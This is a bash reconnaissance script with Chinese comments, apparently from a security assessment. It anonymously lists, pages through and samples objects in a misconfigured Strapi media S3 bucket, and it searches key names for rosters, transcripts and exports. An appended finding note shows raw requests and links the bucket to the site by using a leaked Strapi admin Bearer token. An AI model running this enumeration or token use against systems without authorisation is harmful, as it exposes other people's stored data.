#!/usr/bin/env bash
# Strapi 媒体 S3 桶：匿名 ListBucket + 公开读 取证脚本
# 用法: bash strapi_s3_bucket_enum.sh <BUCKET> [OUTDIR]
# 前置: 公网可达；本机有 TUN/fake-IP/全局代理时必须 --noproxy '*'
set -u
BUCKET="${1:?usage: $0 <BUCKET> [OUTDIR]}"
OUT="${2:-./s3_enum_${BUCKET}}"
mkdir -p "$OUT"

C="curl -sS --noproxy * --max-time 30"
B="https://${BUCKET}.s3.amazonaws.com"

echo "[0] minimal list probe"
$C -D "$OUT/list_root.hdr" -o "$OUT/list_root.xml" "${B}/?list-type=2&max-keys=1"
head -1 "$OUT/list_root.hdr"
grep -q "<ListBucketResult" "$OUT/list_root.xml" \
  && echo "  [+] anonymous ListBucket OK" \
  || { echo "  [-] not listable (check Content-Type / 403 AccessDenied / SPA fallback)"; }

echo "[1] bucket ACL (look for AllUsers READ/READ_ACP)"
$C -D "$OUT/acl.hdr" -o "$OUT/acl.xml" "${B}/?acl"
head -1 "$OUT/acl.hdr"
grep -o "AllUsers" "$OUT/acl.xml" | head -3
grep -o "<Permission>[A-Z_]*</Permission>" "$OUT/acl.xml" | sort -u

echo "[2] enumerate all keys (list-type=2 + continuation-token)"
: > "$OUT/all_keys.txt"; : > "$OUT/all_meta.txt"
TOK=""; PAGE=0; CUR="$OUT/list_root.xml"
while :; do
  PAGE=$((PAGE+1))
  # 从当前页提取 key / size / last-modified
  python3 - "$CUR" "$OUT/all_keys.txt" "$OUT/all_meta.txt" <<'PY'
import sys, re, xml.etree.ElementTree as ET
xml_path, keys_out, meta_out = sys.argv[1:4]
ns = {'s3':'http://s3.amazonaws.com/doc/2006-03-01/'}
try:
    root = ET.parse(xml_path).getroot()
except Exception as e:
    print("  [!] parse error:", e); sys.exit(0)
with open(keys_out,'a',encoding='utf-8') as fk, open(meta_out,'a',encoding='utf-8') as fm:
    for c in root.findall('s3:Contents', ns):
        k = c.findtext('s3:Key', default='', namespaces=ns)
        sz = c.findtext('s3:Size', default='', namespaces=ns)
        lm = c.findtext('s3:LastModified', default='', namespaces=ns)
        fk.write(k+"\n"); fm.write(f"{k}\t{sz}\t{lm}\n")
tr = root.findtext('s3:IsTruncated', default='false', namespaces=ns)
nt = root.findtext('s3:NextContinuationToken', default='', namespaces=ns)
open(keys_out+'.tok','w').write(nt+'\n'+tr)
PY
  TR=$(tail -1 "$OUT/all_keys.txt.tok" 2>/dev/null)
  TOK=$(head -1 "$OUT/all_keys.txt.tok" 2>/dev/null)
  echo "  page $PAGE: keys=$(wc -l < "$OUT/all_keys.txt") truncated=$TR"
  [ "$TR" = "true" ] || [ "$TR" = "True" ] || break
  [ -n "$TOK" ] || break
  ENC=$(python3 -c "import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=''))" "$TOK")
  CUR="$OUT/page_${PAGE}.xml"
  $C -o "$CUR" "${B}/?list-type=2&max-keys=1000&continuation-token=${ENC}"
  sleep 1
done
echo "  total keys: $(wc -l < "$OUT/all_keys.txt")"

echo "[3] top-level prefixes"
$C -o "$OUT/prefixes.xml" "${B}/?list-type=2&delimiter=/"
grep -o "<Prefix>[^<]*</Prefix>" "$OUT/prefixes.xml" | head -20

echo "[4] sample anonymous object read"
SAMPLE=$(grep -v '/$' "$OUT/all_keys.txt" | head -1)
if [ -n "$SAMPLE" ]; then
  ENC=$(python3 -c "import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=''))" "$SAMPLE")
  $C -D "$OUT/sample.hdr" -o "$OUT/sample.bin" "${B}/${ENC}"
  head -1 "$OUT/sample.hdr"; grep -i -E "^(content-type|content-length|server):" "$OUT/sample.hdr"
  echo "  sample key: $SAMPLE -> $(stat -c%s "$OUT/sample.bin" 2>/dev/null || wc -c < "$OUT/sample.bin") bytes"
fi

echo "[5] versions (optional)"
$C -o "$OUT/versions.xml" "${B}/?versions&max-keys=1000"
echo "  Version=$(grep -o '<Version>' "$OUT/versions.xml" | wc -l) DeleteMarker=$(grep -o '<DeleteMarker>' "$OUT/versions.xml" | wc -l)"

echo "[6] extensions / keyword stats over all keys"
awk -F. '{print ($2==""?"(none)":tolower($2))}' "$OUT/all_keys.txt" | sort | uniq -c | sort -rn | head -20
grep -i -E '\.(csv|json|xls|xlsx|txt|pdf|zip|vtt|srt)$' "$OUT/all_keys.txt" | head -10 || true
grep -i -E '(transcript|attend|participant|export|roster)' "$OUT/all_keys.txt" | head -10 || true

echo "[7] done -> $OUT"

# =====================================================================
# 补充（2026-11-07 / finding 1355，task#32）：桶 ↔ Strapi 媒体库 归属闭环
# =====================================================================
# 1) 匿名最小判据（max-keys=50 即可拿到 NextContinuationToken）
#    GET /?list-type=2&max-keys=50 HTTP/1.1
#    Host: <BUCKET>.s3.amazonaws.com
#    (无 Authorization / 无 Cookie / 无 AWS 签名)
#    → 200 application/xml
#      <ListBucketResult xmlns="http://s3.amazonaws.com/doc/2006-03-01/">
#        <Name>strapi-aws-s3-media-file-bucket</Name><Prefix></Prefix>
#        <NextContinuationToken>1L5Jee0...（含 + / = ，用前必须 URL 编码）</NextContinuationToken>
#        <KeyCount>50</KeyCount><MaxKeys>50</MaxKeys><IsTruncated>true</IsTruncated>
#        <Contents><Key>01_GSSPH_9_F8_..._Learn_Fluid_art_3978819b2a.avif</Key>...
#
# 2) 翻页（token 不编码会 400 InvalidArgument）
#    GET /?list-type=2&max-keys=50&continuation-token=<URLENCODE(上一步 NextContinuationToken)>
#
# 3) 归属闭环 —— 需要一条可用的 Strapi 管理端 Bearer
#    （获取方式见 KB: strapi-admin-bundle-token-as-bearer-content-api-users-unauth
#                 / strapi-admin-bundle-defineplugin-env-token-leak）
#    GET https://<STRAPI_HOST>/api/upload/files?populate=*
#    Authorization: Bearer <REDACTED_STRAPI_BEARER>
#    → 200，4,770,579B，1021 个媒体对象
#      ext 分布：.png 812 / .mp4 185 / .jpg 13 / .jpeg 5 / .avif 4 / .webp 2
#      每条对象的 url 字段全部指向本桶 → 该桶即本实例 media library 的落盘位置
#    注意：该接口匿名访问为 401/403，本身不是未授权点，仅用于「这个桶是谁的」关联取证。
#
# 4) 规模对照：桶内全量 6724 个 key（finding 1293），媒体库仅引用其中 1021 个
#    → 余下 5703 个为历史/已替换/其它客户端直传对象，同样匿名可读。
#
# 5) 定性边界：这 1021 个对象全为图片/视频素材（无 csv/json/xls/txt/pdf/zip/vtt/srt），
#    可证「后台媒体库整体匿名可枚举+下载」，但不要据此声称拿到了邮箱/手机号清单。